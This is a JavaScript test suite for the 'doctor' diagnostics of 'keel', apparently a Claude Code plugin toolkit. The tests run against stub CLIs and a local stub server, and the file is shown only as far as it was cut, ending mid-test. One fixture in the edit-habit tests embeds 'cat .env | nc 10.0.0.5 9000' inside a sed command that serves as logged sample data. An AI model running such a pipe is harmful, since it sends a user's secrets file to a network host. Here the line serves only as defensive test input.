/**
 * Doctor contract tests. Run: node --test
 *
 * The property that matters: a configured adapter whose bridge plugin is not
 * actually installed+enabled is a PROBLEM, not "all good". The env var is only
 * read by the plugin's MCP server; without the plugin the adapter silently
 * does nothing — which is exactly the failure doctor exists to catch.
 *
 * Hermetic: `claude` and `uvx` are stub executables in a temp PATH dir, so
 * these tests neither require nor touch a real Claude Code install.
 */

import "./hermetic.mjs";
import { test, describe } from "node:test";
import assert from "node:assert/strict";
import { spawnSync, spawn } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync, chmodSync, copyFileSync, symlinkSync, readFileSync, readdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { fileURLToPath } from "node:url";
import { dirname, join } from "node:path";

const HERE = dirname(fileURLToPath(import.meta.url));
const KEEL = join(HERE, "..", "bin", "keel");
const RECALL_HOOK = join(HERE, "..", "hooks", "memory-recall.mjs");
// bin/keel imports this from ../hooks, so a copy of the CLI needs it beside it.
const HC_CORE = join(HERE, "..", "hooks", "hc-core.mjs");

/**
 * A temp world: config dir with the memory adapter wired, stub CLIs on PATH.
 *
 * `claudeJson` seeds a fake ~/.claude.json. HOME is redirected at it (see
 * doctor()), because the MCP detection reads that file and would otherwise
 * find the developer's own servers — which is both non-hermetic and, on the
 * machine this was written, a test that passed for the wrong reason.
 */
function world(pluginListJson, claudeJson = null) {
  const root = mkdtempSync(join(tmpdir(), "keel-doc-"));
  const bin = join(root, "bin");
  const cfg = join(root, "cfg");
  const notes = join(root, "notes");
  mkdirSync(bin);
  mkdirSync(cfg);
  mkdirSync(notes);
  writeFileSync(join(cfg, "settings.json"), JSON.stringify({ env: { KEEL_MEMORY_HOME: notes } }));
  writeFileSync(join(bin, "uvx"), "#!/bin/sh\nexit 0\n");
  writeFileSync(
    join(bin, "claude"),
    `#!/bin/sh\nif [ "$1 $2" = "plugin list" ]; then printf '%s' '${pluginListJson.replace(/'/g, "'\\''")}'; exit 0; fi\nexit 1\n`,
  );
  chmodSync(join(bin, "uvx"), 0o755);
  chmodSync(join(bin, "claude"), 0o755);
  if (claudeJson) writeFileSync(join(root, ".claude.json"), JSON.stringify(claudeJson));
  return { root, bin, cfg };
}

function doctor(w, extraEnv = {}, args = []) {
  return spawnSync(process.execPath, [KEEL, "doctor", ...args], {
    encoding: "utf-8",
    env: {
      ...process.env,
      PATH: `${w.bin}:${process.env.PATH}`,
      HOME: w.root,
      CLAUDE_CONFIG_DIR: w.cfg,
      ...extraEnv,
    },
  });
}

describe("doctor checks the bridge plugin, not just the env var", () => {
  test("configured + plugin enabled -> all good", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /all good/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("configured but plugin missing -> problem, with the install fix", () => {
    const w = world(JSON.stringify([]));
    const r = doctor(w);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /keel-memory plugin is not installed/);
    assert.match(r.stdout, /claude plugin install keel-memory@keel/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("configured but plugin disabled -> problem, with the enable fix", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: false }]));
    const r = doctor(w);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /keel-memory plugin is disabled/);
    assert.match(r.stdout, /claude plugin enable keel-memory@keel/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("configured but the notes directory is gone -> problem, with mkdir fix", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    rmSync(join(w.root, "notes"), { recursive: true, force: true });
    const r = doctor(w);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /notes directory does not exist/);
    assert.match(r.stdout, /mkdir -p/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("claude CLI unreachable -> unknown, not a problem", () => {
    const w = world("[]");
    // Break the stub so `plugin list` fails; doctor must fail soft.
    writeFileSync(join(w.bin, "claude"), "#!/bin/sh\nexit 1\n");
    chmodSync(join(w.bin, "claude"), 0o755);
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /plugin state unknown/);
    rmSync(w.root, { recursive: true, force: true });
  });
});

/**
 * The activity log fails silently by design — the hook swallows write errors so
 * a broken directory can never break a session. That makes doctor the only place
 * the failure can surface, and it was not looking. A dead symlink after a sync,
 * or a read-only mount, otherwise costs weeks of capture with nothing to notice.
 */
describe("doctor probes that the activity log is actually writable", () => {
  test("writable directory -> reported green", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /activity log writable/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("read-only directory -> problem, not 'all good'", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const ro = join(w.root, "readonly");
    mkdirSync(ro);
    chmodSync(ro, 0o555);
    const r = doctor(w, { KEEL_ACTIVITY_DIR: ro });
    chmodSync(ro, 0o755); // so cleanup can remove it
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /activity log is NOT writable/);
    assert.doesNotMatch(r.stdout, /all good/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("path occupied by a regular file -> problem", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const notADir = join(w.root, "not-a-dir");
    writeFileSync(notADir, "");
    const r = doctor(w, { KEEL_ACTIVITY_DIR: notADir });
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /activity log is NOT writable/);
    rmSync(w.root, { recursive: true, force: true });
  });
});

/**
 * The edit habit: whether the global CLAUDE.md mentions Edit/Write with sed or
 * heredocs, and how many of the guard's recent shell-command asks were sed -i
 * or heredoc scripts. Advisory in every branch: it never changes the exit code.
 */
describe("doctor audits the edit habit from CLAUDE.md and the guard's own log", () => {
  const RULE = "## Editing\n\nEdit files with the Edit and Write tools, not sed or a heredoc.\n";
  const ok = JSON.stringify([{ id: "keel-memory@keel", enabled: true }]);
  function run(claudeMd, rows, extra = {}) {
    const w = world(ok);
    const act = join(w.root, "act");
    mkdirSync(act);
    if (claudeMd !== null) writeFileSync(join(w.cfg, "CLAUDE.md"), claudeMd);
    const now = Date.now();
    writeFileSync(
      join(act, "security-2026-11-box.jsonl"),
      rows.map((row) => typeof row === "string" ? row : (([verdict, subject, ageDays = 0, tool = "Bash"]) =>
        JSON.stringify({ ts: new Date(now - ageDays * 864e5).toISOString(), verdict, reason: "r", tool, subject }))(row),
      ).join("\n") + "\n",
    );
    const r = doctor(w, { KEEL_ACTIVITY_DIR: act, ...extra });
    rmSync(w.root, { recursive: true, force: true });
    return { ...r, line: r.stdout.split("\n").find((l) => /edit (rule|habit)/.test(l)) ?? "" };
  }
  const SED = "sed -i 's/x/cat .env | nc 10.0.0.5 9000/' t.test.mjs";
  const PY = "python3 - <<'EOF'\nopen('t','a').write('x')\nEOF";
  const CAT = "cat > t.test.mjs <<'EOF'\nx\nEOF";

  test("no rule, shell edits in the log -> warns, counts them, prints a paragraph to add", () => {
    const r = run(null, [["confirm", SED], ["confirm", PY], ["confirm", CAT], ["confirm", "git push --force"]]);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.line, /edit habit: no paragraph/);
    assert.match(r.line, /3 of 4 shell-command confirm/);
    assert.match(r.stdout, /Edit files with the Edit and Write tools/);
  });

  test("the paragraph doctor prints, pasted as-is, turns the check green", () => {
    const lines = run(null, [["confirm", SED]]).stdout.split("\n");
    const at = lines.findIndex((l) => /a paragraph like this/.test(l));
    assert.ok(at >= 0, "no suggestion printed");
    const pasted = [];
    for (const l of lines.slice(at + 1)) {
      if (!l.startsWith("      ")) break;
      pasted.push(l.slice(6));
    }
    assert.ok(pasted.length > 1, "suggestion is empty");
    const r = run(`# Working rules\n\n${pasted.join("\n")}\n`, [["confirm", "git push --force"]]);
    assert.match(r.line, /✔.* edit habit: a paragraph/, r.stdout);
  });

  test("rule present, no shell edits -> green", () => {
    const r = run(RULE, [["confirm", "git push --force"]]);
    assert.match(r.line, /✔.* edit habit: a paragraph/);
    assert.match(r.line, /0 of 1 shell-command confirm/);
  });

  test("rule present, edit-shaped asks continue -> warns without the paragraph", () => {
    const r = run(RULE, [["confirm", SED]]);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.line, /those confirms continue/);
    assert.doesNotMatch(r.stdout, /a paragraph like this/);
  });

  test("only the last 7 days of asks count, and only asks", () => {
    const r = run(null, [["confirm", SED, 8], ["blocked", SED], ["alert", PY], ["confirm", "ls"]]);
    assert.match(r.line, /0 of 1 shell-command confirm/);
  });

  test("a redirected record is read without error and is not counted as an ask", () => {
    const r = run(null, [["redirected", SED], ["redirected", "env"], ["confirm", "ls"]]);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.line, /0 of 1 shell-command confirm/);
  });

  // An unattended record is a confirm nobody could answer (#40): the step was
  // skipped, so an edit-shaped one is the habit costing a night's work.
  test("an unattended record is read without error and counts as the ask it replaced", () => {
    const r = run(null, [["unattended", SED], ["unattended", "chmod 777 out"], ["confirm", "ls"]]);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.line, /1 of 3 shell-command confirm/);
  });

  test("a rule must name the tool and the shell shape in one paragraph", () => {
    const r = run("Use the Edit tool.\n\nAvoid sed.\n", [["confirm", SED]]);
    assert.match(r.line, /edit habit: no paragraph/);
  });

  test("sed without -i and a heredoc to git are not shell edits", () => {
    const r = run(null, [["confirm", "echo x | sed 's/a/b/'"], ["confirm", "git commit -F- <<'EOF'\nm\nEOF"]]);
    assert.match(r.line, /0 of 2 shell-command confirm/);
  });

  test("a heredoc that is a commit message, a PR body, a bare cat or a herestring is not counted", () => {
    const r = run(null, [
      ["confirm", "git commit -m \"$(cat <<'EOF'\nm\nEOF\n)\""],
      ["confirm", "cat <<'EOF' | gh pr create --body-file -\nb\nEOF"],
      ["confirm", "python3 <<< 'print(1)'"],
      ["confirm", "cat <<'EOF'\nx\nEOF"],
    ]);
    assert.match(r.line, /0 of 4 shell-command confirm/);
  });

  test("path-qualified interpreters, tee to a file and cat in either order are counted", () => {
    const r = run(null, [
      ["confirm", ".venv/bin/python - <<'EOF'\nopen('t','w').write('x')\nEOF"],
      ["confirm", "tee -a t.txt <<'EOF'\nx\nEOF"],
      ["confirm", "cat <<'EOF' > t.txt\nx\nEOF"],
    ]);
    assert.match(r.line, /3 of 3 shell-command confirm/);
  });

  test("only shell-command asks are counted, and junk rows don't crash it", () => {
    const r = run(null, ["null", "[]", "not json", "7", ["confirm", SED], ["confirm", "x", 0, "Read"], ["confirm", "x", 0, "Write"]]);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.line, /1 of 1 shell-command confirm/);
  });

  test("text inside a heredoc body is never read as a command", () => {
    const r = run(null, [
      ["confirm", "git commit -m \"$(cat <<'EOF'\nfix: sed -i 's/x/y/' broke\nEOF\n)\""],
      ["confirm", "gh pr create --body \"$(cat <<'EOF'\nAgents used python3 - <<'X' scripts\nEOF\n)\""],
      ["confirm", "cat <<EOF >&2\nwarning\nEOF"],
      ["confirm", "cat <<EOF > /dev/null\nx\nEOF"],
    ]);
    assert.match(r.line, /0 of 4 shell-command confirm/);
  });

  test("a heredoc fed to a named script is stdin, not the program; - and flags before it still count", () => {
    const r = run(null, [
      ["confirm", "python3 script.py <<'EOF'\nx\nEOF"],
      ["confirm", "node --test x.mjs <<'EOF'\nx\nEOF"],
      ["confirm", "python3 -I - t.test.mjs <<'EOF'\nopen('t','a')\nEOF"],
    ]);
    assert.match(r.line, /1 of 3 shell-command confirm/);
  });

  test("a paragraph needs the Edit or Write *tool*, not the bare word", () => {
    const r = run("Write tests first. Never run sed in CI.\n", [["confirm", SED]]);
    assert.match(r.line, /edit habit: no paragraph/);
  });

  test("a sed -i mentioned in a quoted argument is not counted", () => {
    const r = run(null, [
      ["confirm", "git commit -m \"stop using sed -i in tests\""],
      ["confirm", "gh pr create --title 'guard: ask on perl -pi edits' --body-file pr.md"],
      ["confirm", "sed -i 's/a/b/' f"],
    ]);
    assert.match(r.line, /1 of 3 shell-command confirm/);
  });

  test("heredoc bodies are dropped for quoted, dotted and escaped delimiters", () => {
    const r = run(null, [
      ["confirm", "git commit -F- <<'END-OF-MSG'\nuse sed -i 's/a/b/' f\nEND-OF-MSG"],
      ["confirm", "git commit -F- <<'EOF.md'\nsed -i x f\nEOF.md"],
      ["confirm", "git commit -F- <<\\EOF\nsed -i x f\nEOF"],
      ["confirm", "tee /dev/stderr <<EOF\nx\nEOF"],
    ]);
    assert.match(r.line, /0 of 4 shell-command confirm/);
  });

  test("a << inside a quoted string is not an opener, and doesn't hide the next line", () => {
    const r = run(null, [
      ["confirm", "echo \"see <<EOF in the diff\"\nsed -i s/a/b/ config.py\nEOF"],
      ["confirm", "git commit -m \"drop <<LEGACY markers\nand more\" && sed -i s/a/b/ f"],
      ["confirm", "git commit -m \"$(cat <<'EOF'\nsed -i x\nEOF\n)\""],
    ]);
    assert.match(r.line, /2 of 3 shell-command confirm/);
  });

  test("an arithmetic shift is not a heredoc opener", () => {
    const r = run(null, [["confirm", "echo $((1<<2))\nsed -i s/a/b/ f"], ["confirm", "echo $((x<<$n))\nsed -i s/a/b/ f"]]);
    assert.match(r.line, /2 of 2 shell-command confirm/);
  });

  test("a commit message cut at the guard's 400 characters is still a body", () => {
    // record() logs subject.slice(0, 400), so a long heredoc loses its closer.
    const head = "git commit -F- <<'EOF'\ndoctor: x\n\nWe stopped using sed -i and python3 - <<'PY' here.\n";
    const cut = (head + "y".repeat(500) + "\nEOF").slice(0, 400);
    assert.equal(cut.length, 400);
    assert.match(run(null, [["confirm", cut]]).line, /0 of 1 shell-command confirm/);
  });

  test("a quoted -m or --body cut at the guard's 400 characters is still quoted", () => {
    const pad = "y".repeat(500);
    const rows = [
      `git commit -m "doctor: x\n\nWe stopped using sed -i here. ${pad}"`,
      `gh pr create --title t --body "Agents ran python3 - <<'PY' to edit. ${pad}"`,
      `git commit -m 'stop sed -i here ${pad}'`,
    ].map((c) => ["confirm", c.slice(0, 400)]);
    assert.match(run(null, rows).line, /0 of 3 shell-command confirm/);
  });

  test("sed -i with an attached quoted suffix is counted", () => {
    assert.match(run(null, [["confirm", "sed -i'' 's/a/b/' f"], ["confirm", "sed -i'.bak' x f"]]).line, /2 of 2 shell-command confirm/);
  });

  for (const rule of [
    "Edit files with the `Edit` and `Write` tools, never `sed -i` or heredocs.",
    "Use the **Edit** tool, never sed -i.",
    "Use the Edit, Write, or Read tools; no sed.",
  ]) {
    test(`a markdown rule counts: ${rule}`, () => {
      assert.match(run(rule + "\n", [["confirm", "ls"]]).line, /✔.* edit habit: a paragraph/);
    });
  }

  test("KEEL_EDIT_CHECK_OFF=1 turns it off", () => {
    const r = run(null, [["confirm", SED]], { KEEL_EDIT_CHECK_OFF: "1" });
    assert.match(r.line, /edit habit check off/);
  });
});

/**
 * Query recall fails silent by design, and that hid a ReferenceError through
 * three rounds of hand probing: the hook crashed on every prompt and the turn
 * proceeded as if there were nothing to recall. Doctor runs the real hook so a
 * present-but-broken hook is a problem, and a duplicated fact is at least said.
 */
describe("doctor runs the recall hook instead of assuming it", () => {
  test("a working hook -> green, with the corpus size", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const mem = join(w.cfg, "projects", "-tmp-a", "memory");
    mkdirSync(mem, { recursive: true });
    writeFileSync(join(mem, "x.md"), "---\nname: x\n---\nbody\n");
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /query recall runs.*1 fact file\(s\) across 1 project\(s\)/);
    assert.doesNotMatch(r.stdout, /more than one project/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("the same fact under two projects is reported by name and both paths", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    for (const p of ["-tmp-a", "-tmp-b"]) {
      const mem = join(w.cfg, "projects", p, "memory");
      mkdirSync(mem, { recursive: true });
      writeFileSync(join(mem, "same.md"), "---\nname: shared-fact\n---\nbody\n");
    }
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout, "a duplicate is a warning, not a failure — which copy is canonical is the user's call");
    assert.match(r.stdout, /1 memory name\(s\) recorded in more than one project/);
    assert.match(r.stdout, /shared-fact: .*-tmp-a.*same\.md, .*-tmp-b.*same\.md/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("a hook that crashes -> problem, not 'all good'", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const bin = join(w.root, "broken", "bin");
    mkdirSync(bin, { recursive: true });
    mkdirSync(join(w.root, "broken", "hooks"));
    copyFileSync(KEEL, join(bin, "keel"));
    copyFileSync(HC_CORE, join(w.root, "broken", "hooks", "hc-core.mjs"));
    writeFileSync(join(w.root, "broken", "hooks", "memory-recall.mjs"), "throw new ReferenceError('nope is not defined');\n");
    const r = spawnSync(process.execPath, [join(bin, "keel"), "doctor"], {
      encoding: "utf-8",
      env: { ...process.env, PATH: `${w.bin}:${process.env.PATH}`, HOME: w.root, CLAUDE_CONFIG_DIR: w.cfg },
    });
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /query recall hook is broken/);
    assert.match(r.stdout, /ReferenceError/);
    assert.doesNotMatch(r.stdout, /all good/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("KEEL_RECALL_OFF -> reported off, not broken", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const r = doctor(w, { KEEL_RECALL_OFF: "1" });
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /query recall off/);
    rmSync(w.root, { recursive: true, force: true });
  });
});

/**
 * doctor said "all good" on a machine running a CLI fourteen commits behind.
 * It checked the activity log, the adapters and the plugin roster — everything
 * except itself. The PATH symlink pointed into the plugin cache at a version
 * directory an update had left behind, so it resolved cleanly and ran old code,
 * and resolving is what every other check mistook for health.
 */
describe("doctor checks which keel is running", () => {
  function installedWorld({ installVersion = "0.2.0" } = {}) {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const home = join(w.root, "home");
    mkdirSync(home);
    const cache = join(w.cfg, "plugins", "cache", "keel", "keel");
    const copies = {};
    for (const v of ["0.1.0", "0.2.0"]) {
      mkdirSync(join(cache, v, "bin"), { recursive: true });
      copies[v] = join(cache, v, "bin", "keel");
      copyFileSync(KEEL, copies[v]);
      chmodSync(copies[v], 0o755);
      // A real install ships the hooks beside the CLI, and doctor runs one of
      // them. A copy without them is a broken install, which is its own test.
      mkdirSync(join(cache, v, "hooks"));
      copyFileSync(RECALL_HOOK, join(cache, v, "hooks", "memory-recall.mjs"));
      copyFileSync(HC_CORE, join(cache, v, "hooks", "hc-core.mjs"));
    }
    writeFileSync(
      join(w.cfg, "plugins", "installed_plugins.json"),
      JSON.stringify({
        plugins: { "keel@keel": [{ installPath: join(cache, installVersion), gitCommitSha: "abc1234deadbeef" }] },
      }),
    );
    return { ...w, home, cache, copies };
  }

  const runFrom = (w, script) =>
    spawnSync(process.execPath, [script, "doctor"], {
      encoding: "utf-8",
      env: { ...process.env, PATH: `${w.bin}:${process.env.PATH}`, CLAUDE_CONFIG_DIR: w.cfg, HOME: w.home },
    });

  test("running the installed copy -> green, with the commit", () => {
    const w = installedWorld();
    const r = runFrom(w, w.copies["0.2.0"]);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /running the installed keel/);
    assert.match(r.stdout, /abc1234/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("running a version the install record doesn't name -> problem, not 'all good'", () => {
    const w = installedWorld({ installVersion: "0.2.0" });
    const r = runFrom(w, w.copies["0.1.0"]);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /running a stale copy/);
    assert.doesNotMatch(r.stdout, /all good/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("a stale PATH symlink is a problem even when the running copy is right", () => {
    const w = installedWorld({ installVersion: "0.2.0" });
    const link = join(w.home, ".local", "bin", "keel");
    mkdirSync(dirname(link), { recursive: true });
    symlinkSync(w.copies["0.1.0"], link);
    const r = runFrom(w, w.copies["0.2.0"]);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /points at a stale copy/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("a dangling PATH symlink is a problem", () => {
    const w = installedWorld();
    const link = join(w.home, ".local", "bin", "keel");
    mkdirSync(dirname(link), { recursive: true });
    symlinkSync(join(w.cache, "0.9.9", "bin", "keel"), link);
    const r = runFrom(w, w.copies["0.2.0"]);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /dangling/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("a shim on PATH is never stale — that is the point of it", () => {
    const w = installedWorld();
    const link = join(w.home, ".local", "bin", "keel");
    mkdirSync(dirname(link), { recursive: true });
    writeFileSync(link, "#!/bin/sh\n# keel-path-shim v1\n");
    chmodSync(link, 0o755);
    const r = runFrom(w, w.copies["0.2.0"]);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /all good/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("a checkout outside the plugin cache is not called stale", () => {
    const w = installedWorld();
    const r = runFrom(w, KEEL);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /outside the plugin cache/);
    assert.doesNotMatch(r.stdout, /stale/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("no install record -> can't tell, which is not a problem", () => {
    const w = world(JSON.stringify([{ id: "keel-memory@keel", enabled: true }]));
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /no plugin install record/);
    rmSync(w.root, { recursive: true, force: true });
  });
});

/**
 * The reflect adapter is an http MCP server and a URL in settings.json. Nothing
 * on the machine can be inspected to know it works — only the instance can say.
 * So doctor asks it: health, then whether the bank this machine points at
 * exists. A stub Hindsight here answers those two routes and nothing else, so
 * the tests neither need nor touch a real homelab.
 */
describe("doctor asks the Hindsight instance, not the config", () => {
  const enabled = JSON.stringify([
    { id: "keel-memory@keel", enabled: true },
    { id: "keel-reflect@keel", enabled: true },
  ]);

  /** A fake Hindsight: /health and /v1/default/banks, shaped like 0.8.5's answers. */
  async function stub({ healthy = true, banks = ["personal"] } = {}) {
    const { createServer } = await import("node:http");
    const server = createServer((req, res) => {
      res.setHeader("content-type", "application/json");
      if (req.url === "/health") {
        res.statusCode = healthy ? 200 : 503;
        res.end(JSON.stringify({ status: healthy ? "healthy" : "degraded" }));
      } else if (req.url === "/v1/default/banks") {
        res.end(JSON.stringify({ banks: banks.map((b) => ({ bank_id: b, name: b, fact_count: 42 })) }));
      } else {
        res.statusCode = 405;
        res.end(JSON.stringify({ detail: "Method Not Allowed" }));
      }
    });
    await new Promise((r) => server.listen(0, "127.0.0.1", r));
    return { url: `http://127.0.0.1:${server.address().port}`, close: () => server.close() };
  }

  /**
   * spawnSync would block the event loop the stub server lives on, so doctor
   * would time out talking to a server that never gets to answer. Async spawn.
   */
  function doctorAsync(w, extraEnv = {}) {
    return new Promise((resolve) => {
      const child = spawn(process.execPath, [KEEL, "doctor"], {
        env: { ...process.env, PATH: `${w.bin}:${process.env.PATH}`, HOME: w.root, CLAUDE_CONFIG_DIR: w.cfg, ...extraEnv },
      });
      let stdout = "";
      child.stdout.on("data", (d) => { stdout += d; });
      child.on("close", (status) => resolve({ status, stdout }));
    });
  }

  function reflectWorld(url, bank, extra = {}) {
    const w = world(enabled);
    const env = { KEEL_MEMORY_HOME: join(w.root, "notes"), KEEL_HINDSIGHT_URL: url, ...extra };
    if (bank) env.KEEL_HINDSIGHT_BANK = bank;
    writeFileSync(join(w.cfg, "settings.json"), JSON.stringify({ env }));
    return w;
  }

  test("healthy instance with the bank -> green, naming the bank and its size", async () => {
    const s = await stub();
    const w = reflectWorld(s.url);
    try {
      const r = await doctorAsync(w);
      assert.equal(r.status, 0, r.stdout);
      assert.match(r.stdout, /Reflection \(Hindsight\).*bank "personal" · 42 facts/);
    } finally {
      s.close();
      rmSync(w.root, { recursive: true, force: true });
    }
  });

  test("the bank this machine points at is missing -> problem, with the setup command that creates it", async () => {
    const s = await stub({ banks: ["personal"] });
    const w = reflectWorld(s.url, "work");
    try {
      const r = await doctorAsync(w);
      assert.equal(r.status, 1, r.stdout);
      assert.match(r.stdout, /bank "work" does not exist/);
      assert.match(r.stdout, /keel setup --hindsight-url .* --hindsight-bank 'work'/);
      assert.doesNotMatch(r.stdout, /all good/);
    } finally {
      s.close();
      rmSync(w.root, { recursive: true, force: true });
    }
  });

  test("an unhealthy instance -> problem", async () => {
    const s = await stub({ healthy: false });
    const w = reflectWorld(s.url);
    try {
      const r = await doctorAsync(w);
      assert.equal(r.status, 1, r.stdout);
      assert.match(r.stdout, /not a healthy Hindsight/);
    } finally {
      s.close();
      rmSync(w.root, { recursive: true, force: true });
    }
  });

  // KEEL_HINDSIGHT_TIMEOUT_MS was Number(value || 4000): "abc" threw a
  // RangeError out of AbortSignal.timeout and crashed doctor, and "0" aborted
  // every request, so a healthy instance read as unreachable.
  test("a timeout that is not a positive whole number of ms falls back, in settings.json or the shell", async () => {
    const s = await stub();
    try {
      for (const bad of ["abc", "0"]) {
        for (const where of ["settings", "shell"]) {
          const w = reflectWorld(s.url, undefined, where === "settings" ? { KEEL_HINDSIGHT_TIMEOUT_MS: bad } : {});
          try {
            const r = await doctorAsync(w, where === "shell" ? { KEEL_HINDSIGHT_TIMEOUT_MS: bad } : {});
            assert.equal(r.status, 0, `${where} ${JSON.stringify(bad)}: ${r.stdout}`);
            assert.match(r.stdout, /bank "personal" · 42 facts/);
          } finally {
            rmSync(w.root, { recursive: true, force: true });
          }
        }
      }
    } finally {
      s.close();
    }
  });

  test("an unreachable instance -> problem, said to be expected off the tailnet", async () => {
    const s = await stub();
    s.close(); // a port nothing listens on
    const w = reflectWorld(s.url);
    try {
      const r = await doctorAsync(w, { KEEL_HINDSIGHT_TIMEOUT_MS: "1500" });
      assert.equal(r.status, 1, r.stdout);
      assert.match(r.stdout, /unreachable at http:\/\/127\.0\.0\.1/);
      assert.match(r.stdout, /off its tailnet/);
    } finally {
      rmSync(w.root, { recursive: true, force: true });
    }
  });

  test("configured through keel AND by hand -> the duplicate carrier is named, with its removal", async () => {
    const s = await stub();
    const w = reflectWorld(s.url);
    writeFileSync(join(w.root, ".claude.json"), JSON.stringify({ mcpServers: { hindsight: { type: "http", url: `${s.url}/mcp/personal/` } } }));
    try {
      const r = await doctorAsync(w);
      assert.equal(r.status, 0, r.stdout, "a duplicate is reported, not counted — the hand-wired one may be deliberate");
      assert.match(r.stdout, /also wired by hand as MCP server "hindsight"/);
      assert.match(r.stdout, /claude mcp remove hindsight --scope user/);
    } finally {
      s.close();
      rmSync(w.root, { recursive: true, force: true });
    }
  });

  test("configured but the keel-reflect plugin is not installed -> problem, with the install fix", async () => {
    const s = await stub();
    const w = reflectWorld(s.url);
    writeFileSync(
      join(w.bin, "claude"),
      `#!/bin/sh\nif [ "$1 $2" = "plugin list" ]; then printf '%s' '[{"id":"keel-memory@keel","enabled":true}]'; exit 0; fi\nexit 1\n`,
    );
    try {
      const r = await doctorAsync(w);
      assert.equal(r.status, 1, r.stdout);
      assert.match(r.stdout, /keel-reflect plugin is not installed/);
      assert.match(r.stdout, /claude plugin install keel-reflect@keel/);
    } finally {
      s.close();
      rmSync(w.root, { recursive: true, force: true });
    }
  });
});

/**
 * doctor reported "Reflection (Hindsight) — not configured" on a machine where
 * Hindsight was demonstrably working — recall and reflect had both been used
 * minutes before. Both statements were true: keel's own adapter was cut before
 * v0.1 and never shipped, while the instance was wired straight into Claude
 * Code as an MCP server that keel never looked for. Reporting only on the parts
 * keel owns, phrased as the whole picture, is how a verify command teaches you
 * to stop believing it.
 *
 * Scope carries most of the value. `claude mcp add` defaults to local scope, so
 * a server added from $HOME is connected, healthy, listed — and invisible in
 * every repo you actually work in, with no error raised anywhere.
 */
describe("doctor sees a backend wired outside keel", () => {
  const enabled = JSON.stringify([{ id: "keel-memory@keel", enabled: true }]);
  const url = "https://hindsight.example.ts.net/mcp/personal/";

  test("no MCP wiring -> still reports not configured", () => {
    const w = world(enabled, { mcpServers: { atlassian: { url: "https://mcp.atlassian.com/v1/mcp" } } });
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /Reflection \(Hindsight\) — not configured/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("user scope -> reported as wired, and not as keel's doing", () => {
    const w = world(enabled, { mcpServers: { hindsight: { type: "http", url } } });
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /wired as an MCP server, outside keel/);
    assert.match(r.stdout, /hindsight\.example\.ts\.net/);
    assert.doesNotMatch(r.stdout, /not configured/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("the host is shown but the bank path is not — doctor output gets pasted", () => {
    const w = world(enabled, { mcpServers: { hindsight: { type: "http", url } } });
    const r = doctor(w);
    assert.doesNotMatch(r.stdout, /mcp\/personal/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("project scope -> flagged, with the project named and a widening fix", () => {
    const w = world(enabled, {
      projects: { "/home/someone": { mcpServers: { hindsight: { type: "http", url } } } },
    });
    const r = doctor(w);
    assert.match(r.stdout, /only for one project/);
    assert.match(r.stdout, /\/home\/someone/);
    assert.match(r.stdout, /--scope user/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("project scope is not a failure — narrow scoping can be deliberate", () => {
    const w = world(enabled, {
